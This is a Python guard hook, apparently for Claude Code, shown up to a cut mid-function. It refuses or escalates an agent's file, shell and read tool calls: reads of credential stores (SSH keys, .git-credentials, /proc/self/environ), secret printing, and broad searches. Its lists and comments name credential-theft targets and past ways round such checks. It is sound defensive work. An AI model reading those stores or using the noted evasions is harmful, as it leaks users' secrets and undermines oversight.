#!/usr/bin/env python3
"""
Claude Code PreToolUse guard: refuses, before it happens, what CLAUDE.md says
never to do.

Wired in .claude/settings.json for the file-writing tools (Edit, Write,
MultiEdit, NotebookEdit), the shell tools (Bash, PowerShell, Monitor) and the
read tools (Read, Grep, Glob, NotebookRead — for the private-settings rule) and a
Google Drive connector's MCP tools (for the drive-write rule).
Claude Code passes the tool call as JSON on stdin; this prints one JSON decision
on stdout and always exits 0. When it cannot judge a call — its rules unreadable,
an unexpected error — it refuses anything but a plain read.

Two outcomes per rule:

    deny   refused with the reason. In warn mode (guard-config.json) it is
           allowed instead, and the session is told it would have been refused.
    ask    Claude Code asks the person at the keyboard. Used where the agent
           may legitimately need the change but must not make it alone — the
           files that steer the AI (the guard, the checks, hooks, CI, the
           instruction files), Claude Code's own settings outside the
           repository, a force-push, dropping a database, and the person's
           private settings file. Never downgraded.

This is a first layer, not the authority: the commit hooks and CI re-check what
reaches a pull request, and a shell command can always write a file some way
this cannot parse. Where it cannot parse a command reliably, it asks; where a command
hides what it runs, it refuses it.

Every decision other than allow is appended to .factory/guard-log.jsonl with
the rule, the tool and the path — never the command or the content, which may
hold the secret being refused.

Python 3, standard library only; test_guard.py is the self-test table CI runs.
"""

from __future__ import annotations

import datetime
import fnmatch
import hashlib
import itertools
import json
import os
import posixpath
import re
import shlex
import subprocess
import sys
import tempfile
import time
from dataclasses import dataclass
from typing import Callable, Iterable

HERE = os.path.dirname(os.path.abspath(__file__))
CONFIG_PATH = os.path.join(HERE, "guard-config.json")
LOG_RELATIVE = os.path.join(".factory", "guard-log.jsonl")
REASON_LOGGED = 120

FACTORY_CONFIG = os.path.join(os.path.dirname(HERE), "factory.toml")

DENY = "deny"
ASK = "ask"
# Allowed, with a note to the session: a rule a project set to warn (`[guard] archive_search = "warn"`).
NOTE = "note"

FILE_TOOLS = frozenset({"Edit", "Write", "MultiEdit", "NotebookEdit"})
SHELL_TOOLS = frozenset({"Bash", "PowerShell", "Monitor"})

LOCAL_DB_HOSTS = frozenset({"localhost", "127.0.0.1", "::1"})


@dataclass(frozen=True)
class Rules:
    """This repository's "never" rules — `[guard]` in factory.toml. The guard carries none of its own."""
    protected_branches: frozenset[str]
    base_ref: str
    read_only: tuple[str, ...]
    read_only_maintained: tuple[str, ...]
    read_only_reason: str
    applied: tuple[str, ...]
    applied_reason: str
    never_by_hand: tuple[str, ...]
    never_by_hand_reason: str
    ask: tuple[str, ...]
    ask_except: tuple[str, ...]
    generated: dict[str, str]
    non_dev_target: re.Pattern
    dotnet_ef: bool
    appsettings_secrets: bool
    service_accounts: tuple[str, ...] = ()
    private_settings: str = ""
    env_prefix: str = ""
    # Google Drive (H4): an MCP tool whose name `drive_connector` matches is a Drive connector's; it passes
    # only when its own name starts with one of `drive_read_verbs`. `rclone_deleting` are the rclone
    # commands that delete on a remote.
    drive_connector: re.Pattern = re.compile(r"(?!)")
    drive_read_verbs: tuple[str, ...] = ()
    rclone_deleting: tuple[str, ...] = ()
    drive_reason: str = ""
    # Tools decided against here (H12): ((name globs), reason) — installing or running one is refused.
    banned_tools: tuple[tuple[tuple[str, ...], str], ...] = ()
    # The closed history (Book D178): a search that would read it into the session without naming it is
    # refused ("refuse"), noted ("warn"), or let through ("off").
    archive: str = "docs/archive"
    archive_search: str = "refuse"


class RulesUnavailable(Exception):
    """The guard's rules could not be read; the guard then says so rather than guess."""


class GitUnavailable(Exception):
    """git did not answer (missing, or too slow); the guard then refuses rather than read silence as "no"."""


class TooSlowToJudge(Exception):
    """The globs a command names took longer to match than the guard may spend: a hook past its time limit
    does not block, so the guard refuses instead of running on."""


# When the guard must have answered by (time.monotonic()), set once per call: Claude Code's hook limit is 30 s and
# a hook past it does not block, so a command too long to judge in time is refused (Book D131). None in tests.
DEADLINE_SECONDS = 20
DEADLINE: list[float | None] = [None]


def check_deadline() -> None:
    if DEADLINE[0] is not None and time.monotonic() > DEADLINE[0]:
        raise TooSlowToJudge()


_RULES: list[Rules] = []


def settings() -> dict:
    """factory.toml merged over the Book's defaults beside it (book_config.py, in the guard's parent folder). A
    loader or a defaults file that cannot be read is no empty layer: the guard then cannot judge, and says so."""
    folder = os.path.dirname(FACTORY_CONFIG)
    if os.path.dirname(HERE) not in sys.path:
        sys.path.insert(0, os.path.dirname(HERE))
    import book_config
    prefix = "devtools/factory/"

    def read(rel: str) -> str | None:
        path = os.path.join(folder, rel[len(prefix):] if rel.startswith(prefix) else rel)
        if not os.path.isfile(path):
            return None
        with open(path, encoding="utf-8") as handle:
            return handle.read()
    with open(FACTORY_CONFIG, encoding="utf-8") as handle:
        return book_config.load_text(handle.read(), read, FACTORY_CONFIG)


def rules() -> Rules:
    if _RULES:
        return _RULES[0]
    try:
        import tomllib
    except ModuleNotFoundError as error:
        raise RulesUnavailable("the guard needs Python 3.11+ to read factory.toml") from error
    try:
        raw = settings()
        guard = raw["guard"]
        words = "|".join(re.escape(word) for word in guard.get("non_dev_targets", []))
        loaded = Rules(
            protected_branches=frozenset(raw.get("protected_branches", [])),
            base_ref=raw.get("base_ref", "origin/main"),
            read_only=tuple(guard.get("read_only", [])),
            read_only_maintained=tuple(guard.get("read_only_maintained", [])),
            read_only_reason=guard.get("read_only_reason", "is read-only."),
            applied=tuple(guard.get("applied", [])),
            applied_reason=guard.get("applied_reason", "is already on the base branch; never change it."),
            never_by_hand=tuple(guard.get("never_by_hand", [])),
            never_by_hand_reason=guard.get("never_by_hand_reason", "is written by a tool, never by hand."),
            ask=tuple(guard.get("ask", [])),
            ask_except=tuple(guard.get("ask_except", [])),
            generated=dict(guard.get("generated", {})),
            non_dev_target=re.compile(rf"\b({words})\b" if words else r"(?!)", re.IGNORECASE),
            dotnet_ef=bool(guard.get("dotnet_ef", False)),
            appsettings_secrets=bool(guard.get("appsettings_secrets", False)),
            service_accounts=tuple(guard.get("service_accounts", [])),
            private_settings=str(raw.get("private_settings", "")),
            env_prefix=str((raw.get("book") or {}).get("env_prefix") or ""),
            drive_connector=re.compile(guard.get("drive_connector") or r"(?!)"),
            drive_read_verbs=tuple(str(verb).lower() for verb in guard.get("drive_read_verbs", [])),
            rclone_deleting=tuple(str(command).lower() for command in guard.get("rclone_deleting", [])),
            drive_reason=guard.get("drive_reason", "A session never changes Google Drive."),
            banned_tools=tuple((tuple(str(name).lower() for name in entry["names"]), str(entry["reason"]))
                               for entry in guard.get("banned_tools", [])),
            archive=str(guard.get("archive", "docs/archive")).replace("\\", "/").strip("/"),
            archive_search=archive_mode(guard.get("archive_search", "refuse")),
        )
    except (OSError, ValueError, KeyError, TypeError, AttributeError, ImportError, re.error) as error:
        # A settings error names the file and what is wrong with it (never a value), so the person knows what
        # to restore; the session cannot, since every call is refused until it is.
        detail = f"{type(error).__name__}: {error}" if isinstance(error, ValueError) else type(error).__name__
        raise RulesUnavailable(f"could not read [guard] from {FACTORY_CONFIG}: {detail}. Restore or fix the file "
                               "outside this session (`git checkout -- <file>`)") from error
    _RULES.append(loaded)
    return loaded


def archive_mode(value: object) -> str:
    """`[guard] archive_search`: refuse, warn or off; anything else is a settings error, never read as off."""
    mode = str(value).strip().lower()
    if mode not in ("refuse", "warn", "off"):
        raise ValueError("[guard] archive_search is not refuse, warn or off")
    return mode


def matches(rel: str, patterns: Iterable[str]) -> bool:
    """Case-insensitive globs from the repository root; `*` and `**` both span folders."""
    lower = rel.lower()
    return any(fnmatch.fnmatchcase(lower, pattern.lower()) for pattern in patterns)

SECRET_PATTERNS = (
    ("a private key", re.compile(r"-----BEGIN [A-Z ]*PRIVATE KEY-----")),
    ("an AWS access key", re.compile(r"\bAKIA[0-9A-Z]{16}\b")),
    ("an Atlassian API token", re.compile(r"\bATATT[0-9A-Za-z_\-=]{20,}")),
    ("a Bitbucket app password", re.compile(r"\bATBB[0-9A-Za-z]{20,}")),
    ("a GitHub token", re.compile(r"\b(?:gh[pousr]_[0-9A-Za-z]{30,}|github_pat_[0-9A-Za-z_]{30,})")),
    ("a Slack token", re.compile(r"\bxox[abprs]-[0-9A-Za-z-]{10,}")),
    ("an Anthropic API key", re.compile(r"\bsk-ant-[0-9A-Za-z_\-]{20,}")),
    ("a Google access token", re.compile(r"\bya29\.[0-9A-Za-z_\-]{20,}")),
    ("a Google refresh token", re.compile(r"\b1//0[0-9A-Za-z_\-]{30,}")),
    ("a Google API key", re.compile(r"\bAIza[0-9A-Za-z_\-]{35}\b")),
)
# A path inside someone's home folder names that person and their machine; a repository file says
# `~` or `<you>` instead. Placeholders (`<…>`, `{…}`, `$…`, `%…%`) are fine.
HOME_FOLDER_PATH = re.compile(
    r"(?:\b[A-Za-z]:[\\/]{1,2}(?i:users)[\\/]{1,2}|(?<![\w.…}])/(?:c/)?Users/|(?<![\w.…}])/home/)(?![<{$%~.])"
    r"(?P<name>[A-Za-z0-9][A-Za-z0-9._ -]*)(?=[\\/])")


def personal_home_path(text: str) -> bool:
    """A home-folder path that is a person's — not a shared service account `[guard] service_accounts` names
    (the office server's deploy account, say)."""
    try:
        shared = {name.lower() for name in rules().service_accounts}
    except RulesUnavailable:
        shared = set()
    return any(match.group("name").lower() not in shared for match in HOME_FOLDER_PATH.finditer(text))

# ---------------------------------------------------------------- private settings and credential stores
#
# A person's own settings and credentials live outside every repository (CLAUDE.md, Private settings).
# A session may not read them, print them, or put them in a file: what it never sees it cannot leak.

READ_TOOLS = frozenset({"Read", "Grep", "Glob", "NotebookRead"})
# Pieces of a path or command that name a credential store wherever it sits.
PRIVATE_MARKERS = (".git-credentials", "rclone.conf", ".netrc", ".credentials.json",
                   "id_rsa", "id_ecdsa", "id_ed25519", "/.ssh/", "/.aws/", "/gcloud/", "/.docker/config.json",
                   # GitHub CLI, PostgreSQL, npm and Kubernetes tokens (Book D134).
                   "/.config/gh/hosts.yml", "/gh/hosts.yml", ".pgpass", "pgpass.conf", "/.npmrc", "/.kube/config")
# Files that hold a project's secrets by convention, named exactly (`.env.example` is a template, not one): Book D140.
SECRET_FILE_NAMES = frozenset({".env", ".env.local", ".env.development", ".env.production", ".env.staging",
                               ".env.development.local", ".env.production.local"})
# Python code that reads the Book's credential tools' tokens or dumps the environment (Book D140): `import
# bitbucket; bitbucket.token()`, `print(os.environ)`.
PYTHON_CREDENTIAL_CODE = re.compile(
    r"\b(?:import|from)\s+(?:bitbucket|github|jira|drive)\b|\b(?:token|credential)\s*\(|"
    r"os\.environ\b(?!\s*(?:\[|\.get\s*\())|environ\.copy\(|"
    r"(?:environ\[|environ\.get\(|getenv\()\s*['\"][^'\"]*(?:PASSWORD|PASSWD|TOKEN|SECRET|"
    r"CREDENTIAL|API_?KEY|PRIVATE_?KEY)", re.IGNORECASE)
SECRET_VARIABLE = re.compile(r"(PASSWORD|PASSWD|TOKEN|SECRET|CREDENTIAL|API_?KEY|PRIVATE_?KEY)", re.IGNORECASE)
PRINTERS = frozenset({"echo", "printf", "write-output", "write-host", "print", "out-host", "out-string"})
# Commands that only test a variable: `test -n "$TOKEN"` is how a session checks a secret is set.
SECRET_CHECKERS = frozenset({"test", "[", "[["})
# Builtins that print every exported variable with its value when given nothing else.
ENVIRONMENT_PRINTERS = (["export"], ["export", "-p"], ["declare"], ["declare", "-p"], ["declare", "-x"],
                        ["typeset"], ["typeset", "-p"], ["typeset", "-x"])


def settings_variable() -> str:
    """factory.settings_variable(): `[book] env_prefix` + LOCAL_SETTINGS, BOOK_LOCAL_SETTINGS without one."""
    try:
        prefix = rules().env_prefix
    except RulesUnavailable:
        prefix = ""
    return (prefix or "BOOK_") + "LOCAL_SETTINGS"


def private_settings_path() -> str:
    """factory.private_settings_path(), without importing factory.py — the self-test holds them equal."""
    if os.environ.get(settings_variable()):
        return os.environ[settings_variable()]
    try:
        configured = rules().private_settings
    except RulesUnavailable:
        configured = ""
    return os.path.expanduser(configured or "~/.ai-factory/local.toml")


def private_markers() -> tuple[str, ...]:
    """PRIVATE_MARKERS, plus the private settings folder's own name (`.<slug>`) wherever it sits."""
    folder = posixpath.basename(posixpath.dirname(private_settings_path().replace("\\", "/")))
    return ((folder.lower(),) if folder.startswith(".") else ()) + PRIVATE_MARKERS


# The home folder and the roaming application-data folder in every shell's spelling: `$HOME`, `${HOME}`,
# `$env:USERPROFILE`, `${env:USERPROFILE}`, `$USERPROFILE`, `%USERPROFILE%` (`rg token $USERPROFILE`
# searched the home folder unseen), and `$APPDATA`'s kin.
HOME_VARIABLE = re.compile(r"\$\{(?:env:)?(?:home|userprofile)\}|\$(?:env:)?(?:home|userprofile)(?!\w)|"
                           r"%(?:home|userprofile)%", re.IGNORECASE)
APPDATA_VARIABLE = re.compile(r"\$\{(?:env:)?appdata\}|\$(?:env:)?appdata(?!\w)|%appdata%", re.IGNORECASE)


def expand_home(text: str) -> str:
    home = os.path.expanduser("~").replace("\\", "/")
    appdata = (os.environ.get("APPDATA") or os.path.join(os.path.expanduser("~"), "AppData", "Roaming")).replace("\\", "/")
    text = HOME_VARIABLE.sub(lambda _: home, text)
    text = APPDATA_VARIABLE.sub(lambda _: appdata, text)
    if text.startswith("~") and (len(text) == 1 or text[1] in "/\\"):
        text = home + text[1:]
    return text


def normal_path(text: str, cwd: str | None = None) -> str:
    """
    `text` as the guard compares paths: `~` and the home folder's variables written out, forward slashes, a
    relative path resolved from `cwd` (the folder the guard follows), `.`, `..` and doubled slashes folded,
    lower case. `~/./.git-cred*`, `~//.git-cred*` and `/proc//self/environ` named a store the
    comparison did not see.
    """
    text = to_native(expand_home(text.strip().strip("'\""))).replace("\\", "/")
    if not text:
        return ""
    if cwd is not None and not os.path.isabs(text):
        text = posixpath.join(str(cwd).replace("\\", "/"), text)
    trailing = text.endswith("/")
    text = long_names(posixpath.normpath(text))
    if text.startswith("//"):
        text = text[1:]  # POSIX keeps a leading `//`; no path the guard compares means anything by it
    return (text + "/" if trailing and text != "/" else text).lower()


def private_places() -> list[tuple[str, bool]]:
    """Where the credential stores PRIVATE_MARKERS names usually are, and whether each is a folder — what a
    wildcard (`~/.git-cred*`, `~/.<slug>*/local.toml`) is compared against, since it holds no marker itself."""
    home = normal_path("~").rstrip("/")
    appdata = normal_path(os.environ.get("APPDATA") or os.path.join(os.path.expanduser("~"), "AppData", "Roaming"))
    mine = normal_path(private_settings_path())
    return [(mine, False), (posixpath.dirname(mine), True), (f"{home}/.git-credentials", False),
            (f"{home}/.netrc", False), (f"{home}/.ssh", True), (f"{home}/.aws", True), (f"{home}/.config/gcloud", True),
            (f"{appdata}/gcloud", True), (f"{appdata}/rclone/rclone.conf", False),
            (f"{home}/.config/rclone/rclone.conf", False), (f"{home}/.docker/config.json", False),
            (f"{home}/.claude/.credentials.json", False), (f"{home}/.config/gh", True), (f"{appdata}/GitHub CLI", True),
            (f"{home}/.pgpass", False), (f"{appdata}/postgresql/pgpass.conf", False), (f"{home}/.npmrc", False),
            (f"{home}/.kube", True)]


def wildcard_segment(name: str, glob: str, dotglob: bool) -> bool:
    """Whether the path segment `name` matches the wildcard segment `glob`. Without `dotglob` a wildcard does not
    match a leading dot, as bash's does not (`~/.claude/*.json` is not `.credentials.json`); PowerShell's does."""
    if not dotglob and name.startswith(".") and not glob.startswith("."):
        return False
    return fnmatch.fnmatchcase(name, glob)


def could_name(pattern: str, place: str, folder: bool, dotglob: bool = True) -> bool:
    """Whether the wildcard path `pattern` can match `place`, a folder above it, or — `folder` — what is inside it.
    Segment by segment, so `*` stays inside one folder as the shell's does."""
    wanted, parts = pattern.rstrip("/").split("/"), place.split("/")
    if not all(wildcard_segment(part, glob, dotglob) for part, glob in zip(parts, wanted)):
        return False
    return len(wanted) <= len(parts) or folder


# Every process's environment, readable as a file on Linux and in Git Bash: `cat /proc/self/environ` prints it.
PROC_ENVIRON = re.compile(r"(^|/)proc/[^/]+/environ/")


def is_private(path_or_token: str, cwd: str | None = None, dotglob: bool = True) -> bool:
    """Does this name a person's private settings or a credential store — or could it, as a wildcard? A relative
    path is resolved from `cwd` when the guard knows it (`cd ~ && cat .git-cred*`). `dotglob`: whether a
    wildcard matches a leading dot (PowerShell, the tools) or not (bash)."""
    text = normal_path(path_or_token, cwd)
    mine = normal_path(private_settings_path())
    # A trailing slash, so the folder itself (`~/.ssh`) matches a marker written for what is inside it.
    text = text.rstrip("/") + "/"
    if any(char in text for char in "*?[") and os.path.isabs(text):
        # A wildcard names no store itself, but the shell expands it to one: `cat ~/.git-cred*`.
        if any(could_name(text, place, folder, dotglob) for place, folder in private_places()):
            return True
    return text.startswith(posixpath.dirname(mine) + "/") or any(m in text for m in private_markers()) \
        or bool(PROC_ENVIRON.search(text)) or posixpath.basename(text.rstrip("/")) in SECRET_FILE_NAMES


def search_root(path: str, cwd: str | None = None) -> str:
    """The folder a search of `path` starts from, as normal_path writes it: a wildcard's own folder
    (`findstr /s x ~/*` searches the home folder), and the filesystem root kept as `/`."""
    text = normal_path(path, cwd)
    if any(char in text for char in "*?["):
        text = posixpath.dirname(text.rstrip("/"))
        while any(char in text for char in "*?["):
            text = posixpath.dirname(text)
    return text.rstrip("/") or ("/" if text.startswith("/") else "")


def home_or_above(path: str, cwd: str | None = None) -> bool:
    """Whether `path` is the home folder or a folder holding it — the root of a search that reaches every store.
    A wildcard's own folder counts: `findstr /s x ~/*`."""
    text = search_root(path, cwd)
    home = normal_path("~").rstrip("/")
    return bool(text) and os.path.isabs(text + "/") and (home == text or home.startswith(text.rstrip("/") + "/"))


def search_reaches_store(path: str, cwd: str | None = None) -> bool:
    """
    Whether a recursive search rooted at `path` reads a credential store: the home folder or above, or any
    folder with a store beneath it (`~/.config`, `~/.claude`, `~/.docker`, `%APPDATA%/rclone`). A
    search inside the repository reaches none.
    """
    if home_or_above(path, cwd) or is_private(path, cwd):
        return True
    root = search_root(path, cwd)
    if not root or not os.path.isabs(root + "/"):
        return False
    prefix = root.rstrip("/") + "/"
    return any(place.startswith(prefix) for place, _ in private_places())


PRIVATE_REASON = ("a person's private settings or a credential store. Those stay outside the repository and are "
                  "never read, printed or copied by a session; the person edits them themselves "
                  "(CLAUDE.md, Private settings).")


def private_finding(what: str) -> Finding:
    return Finding("private-settings", DENY, f"{what} {PRIVATE_REASON}", None)


def is_private_settings_file(target: str, cwd: str | None = None) -> bool:
    return normal_path(target, cwd).rstrip("/") == normal_path(private_settings_path())


def private_file_tool_findings(tool_input: dict, cwd: str | None = None) -> list[Finding]:
    """Writing: the private settings file itself is the person's to confirm; any other store is refused."""
    target = str(tool_input.get("file_path") or tool_input.get("notebook_path") or "")
    if not target or not is_private(target, cwd):
        return []
    if is_private_settings_file(target, cwd):
        return [Finding("private-settings", ASK,
                        "This is the person's private settings file. A person confirms every change to it, and "
                        "its contents are never shown in a session.", None)]
    return [private_finding("This writes")]


STORE_SEARCH = ("This searches a folder that holds a credential store (the home folder or above, or a folder with a "
                "store beneath it). Search the folder you need instead; it holds")


def read_tool_findings(tool: str, tool_input: dict, cwd: str) -> list[Finding]:
    """The read tools: a path naming a store, a Grep glob that can match one, and a Grep whose folder holds one —
    its `path`, or the working folder without one, resolved from there (a `..` chain, `.` in the home
    folder)."""
    path_keys = ("file_path", "notebook_path", "path")
    targets = [str(tool_input.get(key) or "") for key in path_keys]
    if any(target and is_private(target, cwd) for target in targets):
        return [private_finding("This reads")]
    if any(tool_input.get(key) and is_private(str(tool_input[key])) for key in ("pattern", "glob")):
        return [private_finding("This reads")]
    if tool == "Grep" and tool_input.get("glob"):
        # Grep's glob filters the names beneath its path: `~/.config` with `rclone.conf` reads the store.
        if is_private(f"{tool_input.get('path') or '.'}/**/{tool_input['glob']}", cwd):
            return [private_finding("This reads")]
    if tool == "Grep" and search_reaches_store(str(tool_input.get("path") or "."), cwd):
        return [private_finding(STORE_SEARCH)]
    return []


SSH_CLIENTS = frozenset({"ssh", "scp", "sftp"})
IDENTITY_OPTION = re.compile(r"^identityfile\s*[= ]\s*(.+)$", re.IGNORECASE)
# Each client's options that take a value; every other letter is a flag. The first word that is not an
# option ends them: ssh's destination, then its remote command; scp's and sftp's files and hosts.
SSH_OPTIONS_WITH_VALUE = {"ssh": "BbcDEeFIiJLlmOoPpQRSWw", "scp": "cDFiJlmoPSX", "sftp": "BbcDFiJlNoPRSsX"}


def identity_files(name: str, argv: list[str]) -> set[int]:
    """
    The positions in `argv` where ssh, scp or sftp is handed a key file (`-i <key>`, `-i<key>`, `-vi <key>`,
    `-o IdentityFile=<key>`). ssh reads the key in its own process and sends only a signature to the
    server: the session never sees it — the way /book:deploy reaches the office server. Every other
    word is still judged, so `cat ~/.ssh/id_ed25519` and a remote command naming a store stay refused.
    Only the client's own options are read — up to `--` or the first word that is not one — and a key is
    never a word starting with `-` (`scp -i -i <store> host:` copies the store). A key inside the
    private settings folder is not let through.
    """
    if name not in SSH_CLIENTS:
        return set()
    mine = os.path.dirname(private_settings_path().replace("\\", "/").lower()) + "/"
    with_value = SSH_OPTIONS_WITH_VALUE[name]

    def a_key(value: str) -> bool:
        return bool(value) and not value.startswith("-") and \
            not to_native(expand_home(value.strip("'\""))).replace("\\", "/").lower().startswith(mine)

    handed: set[int] = set()
    index = 1
    while index < len(argv):
        arg = argv[index]
        if arg == "--" or not arg.startswith("-") or arg == "-":
            break
        for position, letter in enumerate(arg[1:], 1):
            if letter not in with_value:
                continue
            attached = arg[position + 1:]
            where = index if attached else index + 1
            value = attached or (argv[index + 1] if index + 1 < len(argv) else "")
            if letter == "o":
                match = IDENTITY_OPTION.match(value)
                value = match.group(1) if match else ""
            if letter in "io" and a_key(value):
                handed.add(where)
            index = where
            break
        index += 1
    return handed


def commit_messages(name: str, argv: list[str]) -> set[int]:
    """The positions in `argv` of `git commit`'s message text (`-m <text>`, `-am <text>`, `-m<text>`,
    `--message=<text>`): a message may mention a store by name and reads nothing. Its `-F`/`--file` and
    `-t`/`--template` are files git reads into the commit, so they are still judged."""
    if name != "git":
        return set()
    start = 1 + git_subcommand(argv[1:])
    if argv[start:start + 1] != ["commit"]:
        return set()
    messages: set[int] = set()
    for index in range(start + 1, len(argv)):
        arg = argv[index]
        if arg in ("-m", "--message") or re.fullmatch(r"-[A-Za-z]+m", arg):
            messages.add(index + 1)
        elif arg.startswith("--message=") or (arg.startswith("-m") and len(arg) > 2):
            messages.add(index)
    return messages


CONTENT_SEARCHERS = frozenset({"grep", "egrep", "fgrep", "rg", "ag", "ack", "findstr", "select-string", "sls"})
# Options of grep and rg that take the next word as their value; a word after one is not a folder.
SEARCH_OPTIONS_WITH_VALUE = frozenset({"-e", "-f", "-m", "-A", "-B", "-C", "-d", "-D", "-g", "-t", "-T", "-j", "-M",
                                       "-E", "-r", "--regexp", "--file", "--glob", "--iglob", "--type", "--type-not",
                                       "--max-count", "--context", "--after-context", "--before-context", "--include",
                                       "--exclude", "--exclude-dir", "--threads", "--max-columns", "--encoding",
                                       "--replace", "--max-depth"})


def recursive_search_roots(name: str, args: list[str]) -> list[str]:
    """
    The folders a recursive content search starts from (`grep -r`, `rg`, `ag`, `ack`, `findstr /s`), its pattern
    among them (a pattern judged as a folder only refuses more); none for a search that is not recursive. With no
    folder named it searches the working folder, `.` (`cd ~ && rg token`).
    """
    lowered = [arg.lower() for arg in args]
    recursive = name in ("rg", "ag", "ack") or (
        name in ("grep", "egrep", "fgrep") and any(
            arg in ("--recursive", "--dereference-recursive", "--directories=recurse") or
            grep_cluster_recurses(arg) or (arg == "-d" and lowered[index + 1:index + 2] == ["recurse"])
            for index, arg in enumerate(args))) or (name == "findstr" and "/s" in lowered)
    if not recursive:
        return []
    if name == "findstr":
        return [arg for arg in args if not re.fullmatch(r"/[A-Za-z](:.*)?", arg)] or ["."]
    words, folders = search_words(name, args)
    return words + ([] if folders else ["."])


GREP_FAMILY = ("grep", "egrep", "fgrep")
# The short options that take a value, per searcher: a cluster ends at one (`-ecall` is the pattern "call", `-nm5`
# five matches), and its value is the next word when nothing follows the letter. grep's -r, -E and -T are flags.
SHORT_WITH_VALUE = {"rg": "efmABCgtTjMErd", "ag": "mABCGgp", "ack": "mABC", **{name: "efmABCdD" for name in GREP_FAMILY}}


def grep_cluster_recurses(arg: str) -> bool:
    """Whether a grep short-option cluster asks for recursion: an r or R before any letter that takes a value
    (`-rn`, `-rA3`, `-nR`; not `-er`, the pattern "r")."""
    if not re.fullmatch(r"-[A-Za-z][A-Za-z0-9]*", arg):
        return False
    for letter in arg[1:]:
        if letter in "rR":
            return True
        if letter in SHORT_WITH_VALUE["grep"]:
            return False
    return False


def search_words(name: str, args: list[str], more_with_value: frozenset[str] = frozenset()) -> tuple[list[str], list[str]]:
    """A grep-like search's words that are no option's value, and those of them that are folders (the
    pattern is the first word, unless `-e`/`-f` gave it). `more_with_value` adds long options whose value is a
    separate word."""
    words, skip, given_pattern, ended = [], False, False, False
    value_letters = SHORT_WITH_VALUE.get(name, "")
    for arg in args:
        if skip:
            skip = False
        elif ended or arg == "-":
            words.append(arg)
        elif arg == "--":
            ended = True
        elif value_letters and re.fullmatch(r"-[A-Za-z]", arg):
            skip = arg[1] in value_letters and not (name in GREP_FAMILY and arg[1] in "rET")
            given_pattern = given_pattern or (skip and arg[1] in "ef")
        elif (arg in SEARCH_OPTIONS_WITH_VALUE or arg in more_with_value) and \
                not (name in GREP_FAMILY and arg in ("-r", "-E", "-T")):
            skip = True
            given_pattern = given_pattern or arg in ("-e", "-f", "--regexp", "--file")
        elif arg.startswith(("--regexp=", "--file=")):
            given_pattern = True
        elif re.fullmatch(r"-[A-Za-z][A-Za-z0-9]+", arg):
            for position, letter in enumerate(arg[1:], 1):
                if letter in value_letters:
                    given_pattern = given_pattern or letter in "ef"
                    skip = position == len(arg) - 1
                    break
        elif not arg.startswith("-"):
            words.append(arg)
    return words, (words if given_pattern else words[1:])


# ---------------------------------------------------------------- the closed history (Book D178)
#
# docs/archive/ is closed history, never a current rule (.claude/book/docs.md), and on a mature project as large
# as the live docs. A search whose results would print its text into the session without naming it is refused,
# with how to narrow it; one aimed at the archive, one that leaves it out, one that lists only file names, and a
# read of one file pass. A first layer for the common forms (the Grep tool's content output, grep -r, rg, ag,
# ack), not every one: `git grep`, `findstr /s` and Select-String are not judged.

ARCHIVE_SEARCH = ("This search would print {archive}/ — closed history, never a current rule — into the session "
                  "(.claude/book/docs.md, Book D178). Search the live docs or code you need instead (a narrower "
                  "path), leave the archive out (the Grep tool's glob `!{archive}/**`; rg -g '!{archive}/**'; "
                  "grep --exclude-dir={name}), or list file names only (output_mode files_with_matches; -l). For a "
                  "history question, search {archive}/ itself.")
LISTS_ONLY_LONG = frozenset({"--files-with-matches", "--files-without-match", "--count", "--count-matches", "--files",
                             "--quiet"})
# The short options that print only names or counts, per searcher (rg's -L follows links).
LISTS_ONLY_SHORT = {"rg": "lcq"}
# Long options whose value is a separate word, per searcher, beyond SEARCH_OPTIONS_WITH_VALUE: without them the value
# reads as the pattern and the pattern as a folder (`rg --color never docs src` searches src). grep takes its
# optional values only after `=`, and ag's and ack's --color is a flag, so they are not listed there.
ARCHIVE_OPTIONS_WITH_VALUE = {
    "rg": frozenset({"--color", "--colors", "--sort", "--sortr", "--max-filesize", "--type-add", "--type-clear",
                     "--ignore-file", "--pre", "--pre-glob", "--path-separator", "--context-separator",
                     "--field-match-separator", "--field-context-separator", "--dfa-size-limit", "--regex-size-limit",
                     "--engine", "--hostname-bin", "--hyperlink-format"}),
    "ag": frozenset({"--depth", "--ignore", "--ignore-dir", "--file-search-regex", "--pager", "--path-to-ignore"}),
    "ack": frozenset({"--ignore-dir", "--ignore-directory", "--noignore-dir", "--ignore-file", "--type-add",
                      "--type-set", "--type-del", "--pager", "--output"}),
}
ARCHIVE_SAMPLE = "x.md"  # what the archive holds: Markdown


def archive_inside(start: str, cwd: str, root: str, archive: str) -> str | None:
    """The archive's path from where a search starts, when the search would walk into it from above; None when it
    starts in the archive (the deliberate use), beside it, or the path cannot be compared (another drive)."""
    native = to_native(expand_home(start.strip().strip("'\"") or "."))
    absolute = os.path.realpath(native if os.path.isabs(native) else os.path.join(cwd, native))
    folder = os.path.realpath(os.path.join(root, *archive.split("/")))
    try:
        rel = os.path.relpath(folder, absolute).replace("\\", "/")
    except ValueError:
        return None
    if rel == "." or rel == ".." or rel.startswith("../"):
        return None
    return rel.lower()


def expand_braces(glob: str) -> list[str]:
    """`*.{md,txt}` as `*.md` and `*.txt`: one level is enough for a filter."""
    match = re.search(r"\{([^{}]*)\}", glob)
    if not match:
        return [glob]
    return [glob[:match.start()] + part + glob[match.end():] for part in match.group(1).split(",")]


def glob_pattern(glob: str) -> re.Pattern:
    """A gitignore-style glob as a pattern: `**` spans folders, `*` and `?` stay within one, `[...]` is a class (a
    `]` first in it is literal; one that never closes makes `[` literal)."""
    out, index = [], 0
    while index < len(glob):
        char = glob[index]
        if glob.startswith("**/", index):
            out.append("(?:.*/)?")
            index += 3
            continue
        if glob.startswith("**", index):
            out.append(".*")
            index += 2
            continue
        if char == "*":
            out.append("[^/]*")
        elif char == "?":
            out.append("[^/]")
        elif char == "[":
            first = index + 1
            negated = first < len(glob) and glob[first] in "!^"
            first += negated
            end = glob.find("]", first + 1 if first < len(glob) and glob[first] == "]" else first)
            if end == -1:
                out.append(re.escape(char))
            else:
                body = "".join("\\" + c if c in "\\[]^" else c for c in glob[first:end])
                out.append("[" + ("^" if negated else "") + body + "]")
                index = end + 1
                continue
        else:
            out.append(re.escape(char))
        index += 1
    try:
        return re.compile("".join(out))
    except re.error:
        return re.compile(re.escape(glob))


def glob_reaches(glob: str, inside: str) -> bool:
    """Whether a search glob (rg and gitignore style) matches `inside`, a path from the search's start, or a folder
    it lies in: a glob without a slash matches a name, one with a slash the path from the start."""
    parts = inside.lower().split("/")
    for one in expand_braces(glob.replace("\\", "/").lower()):
        if one.startswith("./"):
            one = one[2:]
        one = one.rstrip("/")
